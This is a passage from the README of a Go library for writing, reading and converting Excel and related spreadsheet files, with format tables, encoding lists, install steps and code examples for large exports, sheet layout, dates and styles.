<p align="center"><img src="https://raw.githubusercontent.com/faber-eng/xlsx-tools-go/main/assets/logo.svg" width="96" alt="xlsx-tools logo"></p>

# xlsx-tools-go

Write, read and convert Excel files in Go, with flat memory for any number of rows. Default limits on text, cells and output stop a small file that makes very much output. See [Read files from users](#read-files-from-users).

This is the Go version of [`@faber-eng/xlsx-tools`](https://github.com/faber-eng/xlsx-tools). For the same input, the two libraries write the same sheet XML. For the same file, they read the same rows. Tests compare the writer, the reader, the conversions, the CSV writer and the templates with the npm package 0.39.1. This document is for Go version v0.28.3.

[Install](#install) · [Quick start](#quick-start) · [Guides](#guides) · [Reference](#reference) · [Limits](#limits) · [Performance](#performance) · [Docs](https://xlsx-tools-go.faberengineering.tech/docs/) · [Changelog](https://github.com/faber-eng/xlsx-tools-go/blob/main/CHANGELOG.md) · [npm version](https://github.com/faber-eng/xlsx-tools)

## Capabilities

| Capability | What it does | Main functions |
|---|---|---|
| Write | Makes `.xlsx` files from HTML tables, rows or objects. It writes one batch of rows at a time with flat memory. | `CreateFile`, `NewWriter`, `Convert` |
| Read | Reads `.xlsx`, `.xls`, `.ods`, and the HTML, XML and text files with an `.xls` name, also in Shift_JIS, GBK, Big5, EUC-KR, ISO-8859-2, ISO-8859-15, KOI8-R and other encodings. It gives one row at a time. | `ReadRows`, `ReadObjects`, `Collect`, `OpenWorkbook`, `OpenWorkbookReader`, `OpenWorkbookStream` |
| Convert | Streams a workbook file to CSV, JSON or NDJSON. Streams CSV or JSON to `.xlsx`. Copies one sheet of any workbook file to `.xlsx`. | `XlsxToCSV`, `XlsxToJSON`, `CSVToXlsx`, `JSONToXlsx`, `XlsToXlsx` and the `...File...` variants |
| Fill a template | Opens a styled `.xlsx` or `.xltx` file with `{{key}}` cells, writes your rows into the marked row, and keeps everything else. The rows below move down, and the formulas, charts and tables follow. | `OpenTemplate`, `OpenTemplateReader`, `OpenTemplateStream` |
| Write CSV | Writes a CSV file row by row from your own values, with flat memory. It writes to a file or to an `io.Writer`. | `CreateCSVFile`, `NewCSVWriter` |
| Command line | Converts files and lists the sheets of a file in a terminal. You write no code. | `xlsx-tools convert`, `xlsx-tools sheets` |

## Supported formats

"Convert from" means that the format is the input of a conversion. "Convert to" means that the format is the output of a conversion.

| Format | File names | Read | Write | Convert from | Convert to | Notes |
|---|---|---|---|---|---|---|
| Excel workbook (Office Open XML) | `.xlsx` | Yes | Yes | To CSV, JSON, NDJSON | From CSV, JSON, NDJSON, `.xls`, `.ods`, HTML, SpreadsheetML, tab text | The reader opens a file with a password. The writer can set one. A template can be an `.xlsx` or `.xltx` file. |
| Excel 97-2003 (BIFF8) | `.xls` | Yes | No | To CSV, JSON, NDJSON, `.xlsx` | No | 65,536 rows and 256 columns in each sheet. A file with a password opens with `WithPassword`. Excel 5.0, 95 and 2.x to 4.x files cause `CodeUnsupported`. |
| OpenDocument spreadsheet (LibreOffice) | `.ods`, `.ots` | Yes | No | To CSV, JSON, NDJSON, `.xlsx` | No | Results of formulas only. A file with a password causes `CodeEncrypted`. |
| HTML table | `.html`, `.htm`, or `.xls` | Yes. One sheet for each `<table>`. | The input of the writer | To CSV, JSON, NDJSON, `.xlsx` | No | The writer takes HTML rows as input. It does not write an HTML file. |
| SpreadsheetML 2003 (Excel "XML Spreadsheet 2003") | `.xml` or `.xls` | Yes | No | To CSV, JSON, NDJSON, `.xlsx` | No | Formula text with `Formulas: true`. |
| Tab-separated text (Excel "Unicode Text", SAP) | `.xls`, `.tsv` | Yes, one sheet | No | To CSV, JSON, NDJSON, `.xlsx` | Yes (command line `.tsv`: CSV with a tab) | Use `--from xls` for a `.txt` file. |
| CSV | `.csv` | No. The reader gives `CodeUnsupported` with a hint for `CSVToXlsx`. | No | To `.xlsx` | From any workbook file | CSV to JSON is not supported. Convert to `.xlsx` first. |
| JSON array | `.json` | No | No | To `.xlsx` | From any workbook file | UTF-8 only. |
| NDJSON (JSON Lines) | `.ndjson`, `.jsonl` | No | No | To `.xlsx` | From any workbook file | UTF-8 only. |

**The reader finds the format from the first bytes, not from the file name.** A file with the wrong extension works. This is the reason that bank and SAP `.xls` files work. See [Read HTML tables, SpreadsheetML and tab-separated text](#read-html-tables-spreadsheetml-and-tab-separated-text) for the detection order.

Not supported: `.xlsb`, `.fods`, Excel 5.0/95 and older `.xls` files, the write of `.xls`, `.ods`, HTML or XML files. Also not supported: `.ods` files with a password.

### Text encodings

The reader decodes HTML, SpreadsheetML and tab-separated text in these encodings. `CSVToXlsx` decodes CSV in the same encodings. The decoders follow the WHATWG Encoding Standard. All 28 single-byte encodings of the standard work. They are the rows from windows-1252 to x-mac-cyrillic.

| Encoding | Used for | Example labels |
|---|---|---|
| UTF-8 | Default for most files | `utf-8`, `utf8` |
| UTF-16 LE and BE | Excel "Unicode Text" | `utf-16`, `utf-16le`, `utf16le`, `utf-16be` |
| windows-1252 | Western Europe | `windows-1252`, `latin1`, `iso-8859-1`, `us-ascii`, `cp1252` |
| windows-1250 | Central Europe | `windows-1250`, `cp1250` |
| windows-1251 | Cyrillic | `windows-1251`, `cp1251` |
| ISO-8859-2 | Central Europe | `iso-8859-2`, `latin2`, `l2` |
| ISO-8859-3 | South Europe | `iso-8859-3`, `latin3`, `l3` |
| ISO-8859-4 | North Europe | `iso-8859-4`, `latin4`, `l4` |
| ISO-8859-5 | Cyrillic | `iso-8859-5`, `cyrillic` |
| ISO-8859-6 | Arabic | `iso-8859-6`, `arabic`, `asmo-708` |
| ISO-8859-7 | Greek | `iso-8859-7`, `greek`, `elot_928` |
| ISO-8859-8 | Hebrew, visual order | `iso-8859-8`, `hebrew`, `visual` |
| ISO-8859-8-I | Hebrew, logical order | `iso-8859-8-i`, `logical` |
| ISO-8859-10 | Nordic | `iso-8859-10`, `latin6`, `l6` |
| ISO-8859-13 | Baltic | `iso-8859-13`, `iso885913` |
| ISO-8859-14 | Celtic | `iso-8859-14`, `iso885914` |
| ISO-8859-15 | Western Europe with the euro sign | `iso-8859-15`, `l9`, `csisolatin9`, `iso885915` |
| ISO-8859-16 | South-East Europe | `iso-8859-16` |
| windows-1253 | Greek | `windows-1253`, `cp1253` |
| windows-1254 | Turkish (also ISO-8859-9) | `windows-1254`, `iso-8859-9`, `latin5`, `cp1254` |
| windows-1255 | Hebrew | `windows-1255`, `cp1255` |
| windows-1256 | Arabic | `windows-1256`, `cp1256` |
| windows-1257 | Baltic | `windows-1257`, `cp1257` |
| windows-1258 | Vietnamese | `windows-1258`, `cp1258` |
| windows-874 | Thai (also TIS-620 and ISO-8859-11) | `windows-874`, `tis-620`, `iso-8859-11`, `dos-874` |
| IBM866 | Cyrillic, DOS | `ibm866`, `cp866`, `866` |
| KOI8-R | Russian | `koi8-r`, `koi8`, `koi8_r` |
| KOI8-U | Ukrainian | `koi8-u`, `koi8-ru` |
| macintosh | Mac Roman | `macintosh`, `mac`, `x-mac-roman` |
| x-mac-cyrillic | Mac Cyrillic | `x-mac-cyrillic`, `x-mac-ukrainian` |
| Shift_JIS | Japanese | `shift_jis`, `sjis`, `windows-31j`, `ms932`, `cp932` |
| EUC-JP | Japanese | `euc-jp` |
| GBK | Simplified Chinese | `gbk`, `gb2312`, `x-gbk`, `cp936` |
| GB18030 | Chinese, all of Unicode | `gb18030` |
| Big5 | Traditional Chinese | `big5`, `big5-hkscs`, `cn-big5`, `cp950` |
| EUC-KR | Korean | `euc-kr`, `windows-949`, `ks_c_5601-1987`, `cp949` |

- **Labels.** Each WHATWG label of these encodings works, in any case, with spaces at the start and the end. The names `utf8`, `utf16le`, `cp932`, `cp936`, `cp949` and `cp950` work too, although they are not WHATWG labels. `latin1` means windows-1252.
- **Order.** A byte order mark wins. Then the `WithEncoding` option. Then the `<meta charset>` of HTML or the `encoding` of the XML declaration. Then the sniff of the bytes. A tab-separated file has no declaration, so set `WithEncoding` for it.
- **Bad bytes.** A byte that the encoding cannot decode becomes U+FFFD. It is never an error.
- **Not supported.** `iso-2022-jp`, `x-user-defined`, the `replacement` encoding, UTF-32 and all other encodings are not supported. A file that declares one of them causes `CodeUnsupported`. The `WithEncoding` option with one of them, or with an unknown label, is an error at once. There are no output encodings: CSV and JSON output is UTF-8.
- **Size.** The decoders are in this module and need no other module. They add about 100 KB to the size of a binary.

| Input | Encodings |
|---|---|
| HTML, SpreadsheetML, tab-separated text (reader) | All encodings of the table. Use `WithEncoding`, or let the reader use the declaration. |
| CSV (`CSVToXlsx`) | All encodings of the table. The default is `"utf8"`. A byte order mark wins over `Encoding`. |
| JSON, NDJSON (`JSONToXlsx`) | UTF-8. |
| CSV, JSON output | UTF-8. `BOM: true` adds the byte order mark for Excel. |

See [Read a file in another encoding](#read-a-file-in-another-encoding) and [From CSV to .xlsx](#from-csv-to-xlsx).

## Features

| Feature | Write | Read | Key facts | Link |
|---|---|---|---|---|
| Streaming with flat memory | Yes | Yes | 1,000,000 rows at 1 CPU: write 4.1 s, read 3.9 s, peak memory 20 MB and 15 MB (Go 1.27). The tests check that the heap stays flat. | [Performance](#performance) |
| Cell types | Numbers, dates, true/false: declare them in the header, or give typed values | `ValueText`, `ValueNumber`, `ValueDate`, `ValueBoolean`, `ValueEmpty` | Values are text by default. Dates before 1900-03-01 stay text. | [Numbers and dates](#numbers-and-dates) |
| Styles from CSS | Yes | No | Background, color, font size and weight, alignment, borders, wrap, underline. 65,490 different styles in each file. | [Styles](#styles) |
| Rich text | `RichText`, or HTML with `Options.RichText` | The plain text | Bold, italic, underline, strikethrough, color, size, superscript and subscript. 1,024 runs in a cell. | [Rich text](#rich-text) |
| Comments | `Comment`, or HTML with `data-comment` | No | The notes of Excel, with an author and a box size. 65,536 in each workbook. | [Comments](#comments) |
| Merged cells | Yes, from `colspan` and `rowspan` | No | 1,048,576 in each sheet. A `rowspan` continues across batches. | [Merged cells](#merged-cells) |
| Formulas | Yes, also array formulas | Yes, with `Formulas: true` (`.xlsx`, SpreadsheetML) | 8,192 characters. The library does not calculate formulas. | [Read formulas](#read-formulas) |
| Links | Yes (`HYPERLINK` formula) | The cell text | `http`, `https`, `mailto`, `ftp`, `file`, `#Sheet!A1`. 255 characters. | [Formulas, links and dropdown lists](#formulas-links-and-dropdown-lists) |
| Dropdown lists | Yes, items or a formula | No | 255 characters of items, or `ListFormula`. | [Formulas, links and dropdown lists](#formulas-links-and-dropdown-lists) |
| Pictures | PNG, JPEG, GIF | Ignored | In a cell or on the sheet. 16 MiB for each picture. 100,000 in each workbook. | [Pictures](#pictures) |
| Charts | Column, bar, line, pie | Ignored | 255 series. 64 charts on a sheet. No cached values. | [Charts](#charts) |
| Many sheets | Yes, any tab order | Yes, by name or index. `SheetInfo.Type` tells a worksheet from a chart sheet. | You write one sheet at a time. | [More than one sheet](#more-than-one-sheet) |
| Files with a password | `.xlsx`, with `Options.Password`. Also templates and conversions. | `.xlsx` and `.xls`, with `WithPassword`. Also templates and conversions. | The writer and the reader put no decrypted data on the disk. | [Write](#write-a-file-with-a-password), [open](#open-a-file-with-a-password) |
| Sheet layout | Freeze rows, filter buttons, column widths, wrap, row height | No | The writer calculates widths from the first 1,000 rows. | [Sheet layout](#sheet-layout) |
| Sheet protection | Yes, with an optional password, allowed actions and unlocked cells | No | It stops an accident. It is not security. | [Protect a sheet](#protect-a-sheet) |
| Conditional formats | Cell value rules, color scales, data bars | No | 1,000 in each sheet. Open ranges such as `C2:C`. | [Conditional formats](#conditional-formats) |
| Column width | Calculated from the content: wide characters count 2, the longest line, the text of the number format, the font size. A `Colspan` cell does not count. `AutoWidthOff` turns it off. `MaxColumnWidth` sets the maximum. | No | 10 to 50 characters by default. Fixed widths always win. | [Column widths](#column-widths) |
| Templates | A styled `.xlsx` or `.xltx` file with `{{key}}` cells. The library writes your rows into the marked rows, moves the rows below, and keeps the formulas, charts and tables right. | No | One or more areas, single values, hidden names for totals above the data. 64 areas. 100,000 rows at 1 CPU with `WriteValues`: 0.52 s of CPU time, peak memory 10 MB. | [Fill a template](#fill-a-template) |
| Objects | `WriteObjects`, `WriteObjectSeq` | `ReadObjects` | The keys come from the header row. | [Write objects](#write-objects) |
| Rows without HTML | `WriteRows`, `WriteSeq` | `ReadRows` | `WriteSeq` takes an `iter.Seq[Row]`. | [Write rows without HTML](#write-rows-without-html) |
| Outputs | A file (`CreateFile`), any `io.Writer`, a `*io.PipeWriter` with `CloseWithError` | | | [Write a large table](#write-a-large-table) |
| Limits for files from users | | `WithMaxSourceBytes`, `WithMaxUncompressedBytes`, `WithMaxTextBytes`, `WithMaxTextChars`, `WithMaxCells`, `MaxOutputBytes`, `MaxCells`, `MaxHTMLCells` | Text, cells and output have default limits. The source size and the inflated bytes have none. A server sets lower values. | [Read files from users](#read-files-from-users) |

Not supported: formula calculation, threaded comments, the read of comments, pivot tables. Of the conditional formats of Excel, only three types are supported. Also not supported: protection of the workbook structure, new protected ranges and hidden formulas.

## Runtimes

| Item | Value |
|---|---|
| Runtime | Go 1.26 or later (`go 1.26.0` in `go.mod`). |
| Tested in CI | Go 1.26 and 1.27 on Ubuntu and Windows. Go 1.27 on macOS. |
| Dependencies | None. The library uses only the Go standard library. |
| Package | A Go module. The command is in `cmd/xlsx-tools`. |

## Install

```sh
go get github.com/faber-eng/xlsx-tools-go
```

To install the command line tool, see [Command line](#command-line):

```sh
go install github.com/faber-eng/xlsx-tools-go/cmd/xlsx-tools@latest
```

## Quick start

### Write

Use `Convert` when the full table is in one HTML string.

```go
package main

import (
	"fmt"
	"os"

	xlsx "github.com/faber-eng/xlsx-tools-go"
)

func main() {
	file, err := os.Create("scores.xlsx")
	if err != nil {
		fmt.Fprintln(os.Stderr, err)
		os.Exit(1)
	}
	defer file.Close()

	table := `<table>
		<tr><th>Name</th><th>Score</th></tr>
		<tr><td>Alice</td><td>95</td></tr>
	</table>`
	if err := xlsx.Convert(file, table, xlsx.Options{}); err != nil {
		fmt.Fprintln(os.Stderr, err)
		os.Exit(1)
	}
}
```

For a large table from a database, see [Write a large table](#write-a-large-table).

### Read

The reader gives one row at a time.

```go
for row, err := range xlsx.ReadRows("orders.xlsx", xlsx.ReadOptions{}) {
	if err != nil {
		return err
	}
	fmt.Println(row.Number, row.Values)
}
```

### Convert

```go
if _, err := xlsx.XlsxFileToCSVFile("orders.xlsx", "orders.csv", xlsx.XlsxToCSVOptions{}); err != nil {
	return err
}
if _, err := xlsx.XlsFileToXlsxFile("old.xls", "new.xlsx", xlsx.XlsToXlsxOptions{}); err != nil {
	return err
}
```

```sh
xlsx-tools convert orders.xlsx orders.csv
```

## Examples

The [`examples`](https://github.com/faber-eng/xlsx-tools-go/tree/main/examples) folder has 26 programs that you can run. They use the same data as the examples of the npm package. Each example reads rows in pages, as from a database.

```sh
go run ./examples/01-flat-table
```

| Example | What it shows |
|---|---|
| [01-flat-table](https://github.com/faber-eng/xlsx-tools-go/tree/main/examples/01-flat-table) | A simple table. Header style, cell colors from the data, escaping. |
| [02-multi-level-header](https://github.com/faber-eng/xlsx-tools-go/tree/main/examples/02-multi-level-header) | Header rows with `colspan` and `rowspan`, and a title row. |
| [03-grouped-rowspan](https://github.com/faber-eng/xlsx-tools-go/tree/main/examples/03-grouped-rowspan) | Body cells with `rowspan` that continue into the next page. |
| [04-large-export](https://github.com/faber-eng/xlsx-tools-go/tree/main/examples/04-large-export) | 1,000,000 rows with flat memory use. |
| [05-outputs](https://github.com/faber-eng/xlsx-tools-go/tree/main/examples/05-outputs) | Output to a file, an HTTP response and a buffer. |
| [06-multiple-sheets](https://github.com/faber-eng/xlsx-tools-go/tree/main/examples/06-multiple-sheets) | More than one sheet. Tab order. Split large data into sheets. |
| [07-numbers-and-dates](https://github.com/faber-eng/xlsx-tools-go/tree/main/examples/07-numbers-and-dates) | Number, date and true/false columns with Excel formats. |
| [08-images](https://github.com/faber-eng/xlsx-tools-go/tree/main/examples/08-images) | Pictures in cells and a logo on the sheet. |
| [09-charts](https://github.com/faber-eng/xlsx-tools-go/tree/main/examples/09-charts) | Column, line and pie charts, also on a summary sheet. |
| [10-merged-header-and-groups](https://github.com/faber-eng/xlsx-tools-go/tree/main/examples/10-merged-header-and-groups) | A title row, a header with two levels and groups of order lines. |
| [11-sales-charts](https://github.com/faber-eng/xlsx-tools-go/tree/main/examples/11-sales-charts) | A column chart and a pie chart on a summary sheet. |
| [12-product-catalog-pictures](https://github.com/faber-eng/xlsx-tools-go/tree/main/examples/12-product-catalog-pictures) | A photo in each row of a catalog and a logo on the sheet. |
| [13-order-form-with-lists](https://github.com/faber-eng/xlsx-tools-go/tree/main/examples/13-order-form-with-lists) | An order sheet with a drop-down list and a total on a second sheet. |
| [14-split-across-sheets](https://github.com/faber-eng/xlsx-tools-go/tree/main/examples/14-split-across-sheets) | Rows that continue on a new sheet when the sheet is full. |
| [15-xlsx-to-buffer](https://github.com/faber-eng/xlsx-tools-go/tree/main/examples/15-xlsx-to-buffer) | A workbook in memory, for an e-mail attachment and a Lambda response. |
| [16-import-objects](https://github.com/faber-eng/xlsx-tools-go/tree/main/examples/16-import-objects) | Read rows as records, check each value and insert in batches. |
| [17-read-bank-export](https://github.com/faber-eng/xlsx-tools-go/tree/main/examples/17-read-bank-export) | Read `.xls` exports that are not real Excel files. |
| [18-convert-old-xls](https://github.com/faber-eng/xlsx-tools-go/tree/main/examples/18-convert-old-xls) | Convert an Excel 97-2003 file (`.xls`) to `.xlsx`. |
| [19-list-sheets](https://github.com/faber-eng/xlsx-tools-go/tree/main/examples/19-list-sheets) | List the sheets. Read a sheet by name or by index. |
| [20-formulas-round-trip](https://github.com/faber-eng/xlsx-tools-go/tree/main/examples/20-formulas-round-trip) | Read formulas, write them again, and remove formulas that are not on an allowlist. |
| [21-workbook-to-json](https://github.com/faber-eng/xlsx-tools-go/tree/main/examples/21-workbook-to-json) | Convert a sheet to JSON or NDJSON, also in an HTTP response. |
| [22-json-to-xlsx](https://github.com/faber-eng/xlsx-tools-go/tree/main/examples/22-json-to-xlsx) | Convert JSON and NDJSON to `.xlsx`, and handle the errors. |
| [23-stop-export-on-timeout](https://github.com/faber-eng/xlsx-tools-go/tree/main/examples/23-stop-export-on-timeout) | Stop an export when a `context.Context` ends and leave no partial file. |
| [24-web-frameworks](https://github.com/faber-eng/xlsx-tools-go/tree/main/examples/24-web-frameworks) | Send an `.xlsx` file as an HTTP download with `net/http`, Gin or Echo. |
| [25-command-line-job](https://github.com/faber-eng/xlsx-tools-go/tree/main/examples/25-command-line-job) | A small tool that converts CSV to `.xlsx`, with flags and exit codes. |
| [26-fill-template](https://github.com/faber-eng/xlsx-tools-go/tree/main/examples/26-fill-template) | Fill an invoice template: single values, a row of lines, a total below and a total above the lines. |

## Guides

Each guide shows one task. The [Reference](#reference) has every option.

### Write a large table

Use `CreateFile` or `NewWriter` when the rows come from a database or an API. Send the rows one page at a time.

```go
func export(path string, pages [][]Order) (err error) {
	writer, err := xlsx.CreateFile(path, xlsx.Options{SheetName: "Orders"})
	if err != nil {
		return err
	}
	defer func() {
		if err != nil {
			err = errors.Join(err, writer.Abort(err))
		}
	}()

	header := `<tr style="font-weight: bold">
		<th>Order</th>
		<th data-type="number" data-format="#,##0.00">Total</th>
		<th data-type="date">Date</th>
	</tr>`
	if err := writer.WriteHeader(header); err != nil {
		return err
	}
	for _, page := range pages {
		var rows strings.Builder
		for _, order := range page {
			rows.WriteString("<tr><td>")
			rows.WriteString(xlsx.Escape(order.Number))
			rows.WriteString("</td><td>")
			rows.WriteString(strconv.FormatFloat(order.Total, 'f', 2, 64))
			rows.WriteString("</td><td>")
			rows.WriteString(order.Date)
			rows.WriteString("</td></tr>")
		}
		if err := writer.WriteChunk(rows.String()); err != nil {
			return err
		}
	}
	_, err = writer.Close()
	return err
}
```

The writer keeps only the open rows and the first 1,000 rows of each sheet in memory. Call `Escape` on each value from the database, so that the value cannot change the HTML.

### Write rows without HTML

`WriteRows` and `WriteSeq` take `Row` values. They do not parse HTML, so they are faster.

```go
rows := []xlsx.Row{
	{Cells: []xlsx.Cell{
		{Value: xlsx.Text("Laptop")},
		{Value: xlsx.Number(1299.5), Style: xlsx.Style{NumberFormat: "#,##0.00"}},
		{Value: xlsx.Date(time.Date(2026, 12, 5, 0, 0, 0, 0, time.UTC))},
		{Value: xlsx.Bool(true)},
	}},
}
if err := writer.WriteRows(rows); err != nil {
	return err
}
```

`WriteSeq` takes an `iter.Seq[xlsx.Row]`. Use it to send rows from a database cursor without a slice.

#### Write plain values

When a cell has only a value, you do not need a `Cell`. `WriteValues` takes a slice of rows, and each row is a slice of `Value`.

```go
rows := [][]xlsx.Value{
	{xlsx.Text("Laptop"), xlsx.Number(1299.5), xlsx.Bool(true)},
	{xlsx.Text("Phone"), xlsx.Number(799), xlsx.Bool(false)},
}
if err := writer.WriteValues(rows); err != nil {
	return err
}
```

The result is the same as `WriteRows` with one `xlsx.Cell{Value: v}` for each value. The bytes are the same, also with column types from a header, column widths, automatic width, open rowspans, row limits and several sheets. The errors have the same messages. An empty row (`nil` or `[]xlsx.Value{}`) writes no row, as in `WriteRows`.

`WriteValues` has these limits:

- A cell has no style, link, list, picture, colspan or rowspan. Use `WriteRows` for such a cell. You can mix both calls in one sheet. A rowspan from an earlier `WriteRows` call also covers the rows of `WriteValues`.
- It writes data rows. To write the header, use `WriteHeader` or `WriteHeaderRows`. Column types of the header still apply to the values.

The writer copies what it needs during the call. It keeps no reference to your slices after the call returns, so you can fill them again for the next batch. A `Value` is much smaller than a `Cell`, so a batch of plain values is also smaller. See [Reuse your rows](#reuse-your-rows).

### More than one sheet

```go
if err := writer.AddSheet("Summary", xlsx.AtPosition(0)); err != nil {
	return err
}
```

Rules:

- Each sheet has its own header, column widths and row limit.
- You cannot go back to a sheet after `AddSheet`.
- `Close` returns each sheet in tab order, with its number of rows.

The options of `AddSheet` are in [`AddSheet`](#addsheetname-options).

#### Hidden sheets

A sheet can be visible, hidden or very hidden. A hidden sheet shows in the Excel menu "Unhide". A very hidden sheet shows only in the VBA editor. Use the `SheetState` option of `Options` for the first sheet. Use `WithSheetState` in `AddSheet` for the other sheets. The values are `SheetVisible` (the default), `SheetHidden` and `SheetVeryHidden`. They are the same values as `SheetInfo.State` of the reader.

```go
if err := writer.AddSheet("Lookup", xlsx.WithSheetState(xlsx.SheetHidden)); err != nil {
	return err
}
```

Rules:

- At least one sheet must stay visible. If all sheets are hidden, `Close` returns an error, and an old file at the path does not change.
- When the first tab is not visible, the writer makes the first visible tab the active tab. A workbook with a visible first tab has the same bytes as before.
- `AddSheet` before the first row names the first sheet. Its `WithSheetState` has priority over `Options.SheetState`.
- A sheet that `SheetOverflow` adds is always visible. The conversions `CSVToXlsx`, `JSONToXlsx` and `XlsToXlsx` write one visible sheet. They refuse `Writer.SheetState` with `ConvertBadOption`.
- A value that is not one of the three states is an error.

### Sheet layout

```go
writer, err := xlsx.NewWriter(output, xlsx.Options{
	FreezeRows:   1,
	AutoFilter:   true,
	MaxRowHeight: 120,
	Columns: []xlsx.Column{
		{Width: 30, VerticalAlign: "top"},
		{Width: 40, Wrap: xlsx.WrapOff},
	},
})
if err != nil {
	return err
}
if _, err := writer.Close(); err != nil {
	return err
}
```

The fields are in [Sheet layout options](#sheet-layout-options). Rules for the row height:

- Without `Columns` and `ColumnWidths`, the writer counts 30 characters for each line. Each line break in the text starts a new line.
- With `Columns` or `ColumnWidths`, the writer uses the width of each column. A text of 100 characters in a column with a width of 20 gets 5 lines. Each line break in the text starts a new line. A column without a width uses the Excel default width of 8.43.
- A cell with `WrapOff`, or with the CSS `white-space: nowrap`, has one line.
- The style of a cell has priority over the settings of its column. `Style.Wrap` and `Style.VerticalAlign` set the same values for one cell. A `VerticalAlign` that is not `"top"`, `"center"` or `"bottom"` is an error. The CSS properties `white-space` and `vertical-align` set them in HTML.

#### Column widths

The writer calculates the width of each column that has no fixed width. These rules apply:

- A wide character counts 2: Chinese, Japanese and Korean characters, full-width forms and most emoji (East Asian Width W and F, Unicode 16.0). Other characters count 1. A surrogate pair counts 1.
- A text with line breaks counts its longest line.
- A number counts the text that its number format shows. This is the integer digits, the group separators, the decimals, `%`, the sign, quoted text and the date letters. A number without a format counts 11 characters at most. A format of more than 255 characters counts as General.
- A cell with a font size counts `ceil(length * fontSize / 11)` characters. Bold does not change the width.
- A cell with a `Colspan` of 2 or more does not count, as in Excel AutoFit. A title over four columns does not make column A wide.
- The width is the longest count plus 2, but not less than 10 and not more than `MaxColumnWidth` (50 by default).

```go
limited, err := xlsx.NewWriter(output, xlsx.Options{MaxColumnWidth: 30})
if err != nil {
	return err
}
if _, err := limited.Close(); err != nil {
	return err
}

immediate, err := xlsx.NewWriter(output, xlsx.Options{AutoWidth: xlsx.AutoWidthOff})
if err != nil {
	return err
}
if _, err := immediate.Close(); err != nil {
	return err
}

mixed, err := xlsx.NewWriter(output, xlsx.Options{ColumnWidths: []float64{8}, AutoWidth: xlsx.AutoWidthOn})
if err != nil {
	return err
}
if _, err := mixed.Close(); err != nil {
	return err
}
```

- `AutoWidthDefault` (the zero value): the writer holds back the first rows, calculates the widths, and writes them. A sheet with fixed widths calculates nothing.
- `AutoWidthOff`: the writer calculates no width and holds back no rows. The first rows reach the output at once. Fixed widths are still written.
- `AutoWidthOn` with fixed widths: the writer writes the fixed widths and calculates the columns that have no fixed width.
- `MaxColumnWidth` is a number from 1 to 255. `0` gives 50. It does not change fixed widths. A value below 10 also sets the minimum width. A bad value is an error.
- For a new sheet, use `WithAutoWidth` and `WithMaxColumnWidth` in `AddSheet`. The options work in `Convert`, `CSVToXlsx`, `JSONToXlsx` and `XlsToXlsx` (in their `Writer` options). A sheet that `SheetOverflow` adds keeps them. On the command line, use `--no-auto-width` and `--max-column-width`.

Version 0.14 changed these rules, so the output of a sheet with wide characters, number formats, font sizes or a `Colspan` can differ from 0.13. To keep the old widths, set `ColumnWidths`.

### Numbers and dates

By default, each value is text. To make numbers, dates and true/false values that Excel can calculate with, give the type in the header.

```go
header := `<tr>
	<th>Item</th>
	<th data-type="number" data-format="#,##0.00">Amount</th>
	<th data-type="date" data-format="dd mmm yyyy">Date</th>
	<th data-type="boolean">Paid</th>
</tr>`
if err := writer.WriteHeader(header); err != nil {
	return err
}
```

| Attribute | On a header cell (`<th>`) | On a body cell (`<td>`) |
|---|---|---|
| `data-type` | Sets the type of all cells in the column. | Sets the type of this cell. It has priority over the column type. |
| `data-format` | Sets the Excel number format of the column. | Sets the number format of this cell. |
| `data-value` | Not used. | The value for Excel. The text in the cell is only for the web page. |

| Type | Accepted text |
|---|---|
| `number` | `1234.5`, `-3`, `1,299.50` |
| `date` | `2026-12-05`, or ISO 8601 with a time |
| `datetime` | `2026-12-05 14:30`, `2026-12-05T14:30:00Z`, `2026-12-05T14:30:00+02:00` |
| `boolean` | `true`, `false`, `yes`, `no`, `1`, `0` |
| `text` | All text. Use it for IDs such as `007`. |

- **Text that does not match the type stays text.** The export does not fail.
- **Use `data-value` for formatted text.** For `$1,299.50`, write `<td data-value="1299.5">$1,299.50</td>`.
- **Dates before 1 March 1900 stay text.** Excel shows these dates incorrectly. A date after 9999-12-31 23:59:59.999 stays text too. This is also the rule for `Date`: the cell gets the text `1899-06-01`, or `1899-06-01 10:30:00` with a time, in `Options.Location`. The zero `time.Time` is an empty cell, because programs use it for "no value".
- **The writer removes characters that XML cannot hold.** These are control characters other than tab, line feed and carriage return, U+FFFE, U+FFFF, and bytes that are not valid UTF-8. The rest of the text stays, and there is no error.
- **An empty text is an empty cell.** The reader gives `ValueEmpty` for it.
- **`NaN` and infinity become the text `NaN` and `Infinity`.** Excel has no number for them. As the result of a formula, the writer leaves them out, but not in a cell of the type `text`.
- **A time zone gives the UTC clock time.** Excel has no time zones. A text with `Z` or an offset (`+05:30`, `-0800`) becomes the UTC date and time. For example, `2026-12-05T14:30:00+02:00` becomes 12:30 on 5 December. The time zone of the computer and `Options.Location` have no effect on it. The zone is valid only after a time. The hours of the offset are 0 to 23, and the minutes are 0 to 59. The date and time after the shift must be in the range of Excel. A text that breaks one of these rules stays text. `2026-12-05+05:00` and `2024-01-15-1234` have no time, so they stay text.
- **A date without a format** gets `yyyy-mm-dd`. A date and time without a format gets `yyyy-mm-dd hh:mm:ss`.

### Styles

Put CSS in the `style` attribute of `<td>`, `<th>` or `<tr>`. A style on a cell has priority over the style on its row.

| CSS property | Values |
|---|---|
| `background-color`, `background` | `#rgb`, `#rrggbb`, `rgb()`, `rgba()`, color names such as `red` |
| `color` | The same values as `background-color` |
| `font-size` | A size in pixels, for example `14px` |
| `font-weight` | `bold`, `normal`, or a number. 600 or more is bold. |
| `text-align` | `left`, `center`, `right` |
| `border` | For example `1px solid #333333` |
| `border-color` | A color |
| `border-style` | `thin`, `medium`, `thick`, `none`, `solid`, `hidden` |

Classes: `text-left`, `text-center`, `text-right`, `bold`, `font-bold`, `font-normal`, `border-none`.

The default style is Calibri 11, centered text that goes on more than one line when necessary, thin borders and no fill. Excel shows its gridlines. Set `BackgroundColor` or the CSS `background-color` to fill a cell. The values `none` and `transparent` also give no fill.

A `Style` refuses a value that Excel does not know:

- `TextAlign` takes `left`, `center`, `right`, `justify`, `fill`, `general`, `centerContinuous` and `distributed`.
- `BorderStyle` takes `none`, `thin`, `medium`, `thick`, `hair`, `dotted`, `dashed`, `double`, `dashDot`, `dashDotDot`, `mediumDashed`, `mediumDashDot`, `mediumDashDotDot` and `slantDashDot`.
- `FontSize` takes a number from 1 to 409. 0 is the default size.

`Style.Underline` is `UnderlineOn` or `UnderlineOff`. In CSS, `text-decoration: underline` and `text-decoration: none` set it.

### Rich text

A cell can have parts of a text with their own format. Use `RichText` with a list of runs. `Run` makes one run.

```go
note := xlsx.RichText(xlsx.Run("Pay before "), xlsx.Run("Friday").Bold().Color("#c00000"))
